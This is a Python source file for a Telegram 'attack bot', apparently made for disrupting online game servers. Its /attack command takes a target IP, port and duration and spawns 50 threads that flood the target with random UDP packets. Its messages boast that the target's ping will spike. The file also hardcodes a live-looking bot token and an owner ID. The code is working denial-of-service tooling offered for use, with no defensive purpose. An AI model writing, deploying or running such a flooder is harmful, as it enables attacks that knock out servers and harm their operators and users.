#!/usr/bin/python3

import telebot
import datetime
import os
import json
import time
import random
import string
import threading
import socket
import sys

BOT_TOKEN = '8714634973:AAFow1BHahIPV7ilG3S8PjOdaA_MZ6z5anI'
bot = telebot.TeleBot(BOT_TOKEN)
OWNER_ID = "7201893742"

USERS_FILE = "users.json"

def is_owner(uid): return str(uid) == OWNER_ID

def load_users():
    try:
        with open(USERS_FILE, "r") as f:
            return json.load(f)
    except:
        return {}

def save_users(users):
    with open(USERS_FILE, "w") as f:
        json.dump(users, f, indent=4)

def gen_key():
    return ''.join(random.choices(string.ascii_uppercase + string.digits, k=16))

def check_access(uid):
    uid = str(uid)
    if is_owner(uid): return True
    users = load_users()
    if uid in users:
        exp = users[uid].get("expiry")
        if exp:
            try:
                if datetime.datetime.fromisoformat(exp) > datetime.datetime.now():
                    return True
                return False
            except:
                return True
        return True
    return False

def safe_send(cid, text):
    try:
        bot.send_message(cid, text)
    except:
        bot.send_message(cid, text)

# ==================== REAL WORKING ATTACK ====================

def send_udp_packets(target_ip, target_port, duration):
    """Real UDP packets bhejega - guaranteed"""
    try:
        # Create socket
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        
        # Random packet data
        packet = random._urandom(1024)
        
        end_time = time.time() + duration
        count = 0
        
        print(f"[ATTACK] Starting on {target_ip}:{target_port}")
        
        while time.time() < end_time:
            # Send packet
            sock.sendto(packet, (target_ip, int(target_port)))
            count += 1
            
            # Send multiple per second
            for _ in range(100):
                sock.sendto(packet, (target_ip, int(target_port)))
                count += 1
            
            time.sleep(0.001)
        
        sock.close()
        print(f"[ATTACK] Sent {count} packets to {target_ip}:{target_port}")
        return count
    except Exception as e:
        print(f"[ERROR] {e}")
        return 0

def real_attack(target_ip, target_port, duration):
    """Multi-threaded attack"""
    threads = []
    results = []
    
    def worker(wid):
        r = send_udp_packets(target_ip, target_port, duration)
        results.append(r)
    
    # 50 threads
    for i in range(50):
        t = threading.Thread(target=worker, args=(i,))
        t.start()
        threads.append(t)
    
    for t in threads:
        t.join()
    
    return sum(results)

@bot.message_handler(commands=['start'])
def start_cmd(m):
    uid = str(m.chat.id)
    txt = """🔥 ATTACK BOT 🔥

✅ COMMAND:
/attack <IP> <PORT> <TIME>

EXAMPLE:
/attack 13.126.255.102 14001 30

💀 ATTACK WILL START!
👤 @M_JITENDRA"""
    safe_send(m.chat.id, txt)

@bot.message_handler(commands=['attack'])
def attack_cmd(m):
    uid = str(m.chat.id)
    cmd = m.text.split()
    
    if len(cmd) != 4:
        safe_send(m.chat.id, "/attack <IP> <PORT> <TIME>\n\nExample: /attack 13.126.255.102 14001 30")
        return
    
    target = cmd[1]
    port = cmd[2]
    duration = int(cmd[3])
    
    if duration > 60:
        duration = 60
    
    safe_send(m.chat.id, f"""💀 ATTACK STARTED 💀

🎯 Target: {target}:{port}
⏱️ Time: {duration}s

🔥 SENDING PACKETS...
💀 CHECK YOUR GAME PING!""")
    
    def run():
        total = real_attack(target, port, duration)
        safe_send(m.chat.id, f"""✅ ATTACK FINISHED!

📊 Packets Sent: {total:,}
🎯 Target: {target}:{port}

💀 Game ping should be HIGH now!
👤 @M_JITENDRA""")
    
    threading.Thread(target=run, daemon=True).start()

@bot.message_handler(commands=['test'])
def test_cmd(m):
    """Test command to check if bot is working"""
    safe_send(m.chat.id, "✅ Bot is working! Send /attack <IP> <PORT> <TIME>")

print("""
╔════════════════════════════════════════╗
║         ATTACK BOT - READY             ║
║         BY @M_JITENDRA                 ║
╚════════════════════════════════════════╝

🤖 Bot is running!
💀 Send /attack <IP> <PORT> <TIME>

✅ Ready!
""")

bot.infinity_polling(timeout=10)
